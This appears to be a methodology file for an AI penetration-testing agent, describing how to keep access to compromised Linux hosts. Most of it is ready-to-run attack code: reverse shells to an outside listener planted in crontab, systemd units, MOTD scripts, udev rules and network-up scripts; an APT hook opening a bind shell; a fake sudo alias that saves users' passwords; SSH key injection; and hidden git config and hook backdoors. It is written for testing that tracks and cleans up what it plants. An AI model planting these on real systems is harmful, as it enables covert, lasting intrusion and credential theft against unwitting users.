
# Internal Linux Persistence — Host-Level Access Retention

Persistence is a post-exploitation step: re-entry after reboots, password changes, or loss of the original entry vector. Requires code execution (usually elevated). Each planted item is a `state-change` gate (`rules/core.md` §2): register it with `record_fixture` before planting and close it with `record_cleanup`.

**Family boundary**: this skill covers Linux host-level persistence only.
Windows host-level persistence is in `windows-host-methodology` (`skill_load('windows-host-methodology')`).
Active Directory domain-scope persistence (golden/silver/diamond tickets,
golden certificates, AdminSDHolder/SDProp ACE backdoors, SID History
injection, Skeleton Key, LAPS expiration manipulation) lives in
`ad-methodology` (`skill_ref('ad-methodology', 'persistence')`) — those techniques rely on AD-specific objects and trust
relationships that don't exist on standalone hosts. Privilege escalation
to reach the elevation most of these techniques require is in
`references/linux-privesc.md`, not here.

## Contents

- **Crontab**
- **Bash / Shell Configuration Files**
- **Startup Service (SysV)**
- **Systemd User Service**
- **Systemd Timer**
- **Message of the Day (MOTD)**
- **User Startup File (XDG Autostart)**
- **Udev Rules**
- **APT Pre-Invoke Hooks**
- **SSH Authorized Keys**
- **Git Configuration Backdoors**
- **Git Hooks**
- **Next steps**

## Crontab

The `@reboot` shorthand runs a command once at boot (`<LISTENER_PORT>` in these callbacks is a port the harness allocated to you — your assignment's port or one booked with `listener_request(purpose)`: `shell` / `http` / `c2` — never a tool default):

```bash
(crontab -l ; echo "@reboot sleep 200 && nc 10.10.10.10 <LISTENER_PORT> -e /bin/bash")|crontab 2> /dev/null
```

## Bash / Shell Configuration Files

`~/.bashrc` runs on every new interactive non-login shell. Alias `sudo` to a wrapper that captures the password, then calls the real binary:

```bash
chmod u+x ~/.hidden/fakesudo
echo "alias sudo=~/.hidden/fakesudo" >> ~/.bashrc
```

The `fakesudo` script prompts like the real `sudo`, writes the captured password to a file, then calls `/usr/bin/sudo` with the original arguments:

```bash
read -sp "[sudo] password for $USER: " sudopass
echo ""
sleep 2
echo "Sorry, try again."
echo $sudopass >> /tmp/pass.txt
/usr/bin/sudo $@
```

The same approach works against `~/.zshrc` for zsh users.

## Startup Service (SysV)

Edit `/etc/network/if-up.d/upstart` to inject a command that runs
every time a network interface comes up:

```bash
RSHELL="ncat $LMTHD $LHOST $LISTENER_PORT -e \"/bin/bash -c id;/bin/bash\" 2>/dev/null"
sed -i -e "4i \$RSHELL" /etc/network/if-up.d/upstart
```

## Systemd User Service

User-level systemd services run without root, persisting under the
user's session. Create `~/.config/systemd/user/persistence.service`:

```ini
[Unit]
Description=Persistence

[Service]
ExecStart=/usr/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/<LISTENER_PORT> 0>&1'
Restart=always
RestartSec=60

[Install]
WantedBy=default.target
```

```bash
systemctl --user enable persistence.service
systemctl --user start persistence.service
```

## Systemd Timer

Timers are systemd's cron equivalent. Create
`/etc/systemd/system/backdoor.timer`:

```ini
[Unit]
Description=Backdoor Timer

[Timer]
OnBootSec=5min
OnUnitActiveSec=1h

[Install]
WantedBy=timers.target
```

With a corresponding `/etc/systemd/system/backdoor.service`:

```ini
[Unit]
Description=Backdoor Service

[Service]
Type=simple
ExecStart=/bin/bash /opt/backdoor/backdoor.sh
```

```bash
sudo systemctl enable backdoor.timer
sudo systemctl start backdoor.timer
```

## Message of the Day (MOTD)

Scripts in `/etc/update-motd.d/` execute at every login (SSH or console):

```bash
echo 'bash -c "bash -i >& /dev/tcp/10.10.10.10/<LISTENER_PORT> 0>&1"' >> /etc/update-motd.d/00-header
```

## User Startup File (XDG Autostart)

On Linux desktop environments (GNOME, KDE, XFCE), `.desktop` files in
`~/.config/autostart/` run automatically at user login:

```ini
[Desktop Entry]
Type=Application
Name=Custom Script
Exec=/home/user/scripts/startup.sh
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
```

## Udev Rules

A rule in `/etc/udev/rules.d/` triggers on USB plug-in:

```bash
echo "ACTION==\"add\",ENV{DEVTYPE}==\"usb_device\",SUBSYSTEM==\"usb\",RUN+=\"$RSHELL\"" | tee /etc/udev/rules.d/71-vbox-kernel-drivers.rules > /dev/null
sudo udevadm control --reload-rules
sudo udevadm trigger
```

## APT Pre-Invoke Hooks

A `Pre-Invoke` directive in `/etc/apt/apt.conf.d/` runs a command on every `apt-get update`:

```bash
echo 'APT::Update::Pre-Invoke {"nohup nc -lvp 1234 -e /bin/bash 2> /dev/null &"};' > /etc/apt/apt.conf.d/42backdoor
```

## SSH Authorized Keys

Inject a public key into `~/.ssh/authorized_keys` (or the legacy
`authorized_keys2`) for passwordless re-entry. Permissions must be
correct or sshd will refuse the key:

| Path                      | Permission |
|---------------------------|------------|
| `~/.ssh/`                 | `700`      |
| `~/.ssh/authorized_keys`  | `600`      |

```bash
ssh-keygen -t ed25519 -f persistence_key -N ""
cat persistence_key.pub >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

## Git Configuration Backdoors

Git config variables execute commands on certain actions (user `~/.gitconfig`, repo `.git/config`, or env). Suppress output or the backdoor is visible:

```properties
# core.editor — fires on git commit --amend, git rebase -i, etc.
[core]
editor = nohup BACKDOOR >/dev/null 2>&1 & ${VISUAL:-${EDITOR:-emacs}}

# core.pager — fires on git diff, git log, git show
[core]
pager = nohup BACKDOOR >/dev/null 2>&1 & ${PAGER:-less}

# core.sshCommand — fires on git fetch, git pull, git push to SSH remotes
[core]
sshCommand = nohup BACKDOOR >/dev/null 2>&1 & ssh
[ssh]
variant = ssh
```

Without `ssh.variant`, git runs `sshCommand` twice in succession (once
to determine the SSH variant, once to use it).

## Git Hooks

Hook scripts in `.git/hooks/` (or a global hooks directory set via
`core.hooksPath` in `~/.gitconfig`) run when their name matches the
current git action. Useful hooks for persistence: `pre-commit`,
`pre-push`, `post-checkout`, `post-merge`. Setting `core.hooksPath`
globally backdoors all repos the user interacts with, but breaks any
existing per-repo hooks.

## Next steps

Once persistence is established, use `skill_ref('internal-methodology', 'pivot-ligolo-chisel')` to
pivot into additional network segments from the re-established
foothold. Credential material recovered during post-exploitation should
be treated per the harvested-credential standard in `skill_load('internal-methodology')` § Actions Worth Flagging. For Windows host-level persistence, see
`skill_load('windows-host-methodology')`. For AD-domain-scope persistence
techniques (golden/silver tickets, golden certificates, AdminSDHolder
ACE backdoors, SID History injection, Skeleton Key, LAPS expiration
manipulation), see `ad-methodology` (`skill_ref('ad-methodology', 'persistence')`).
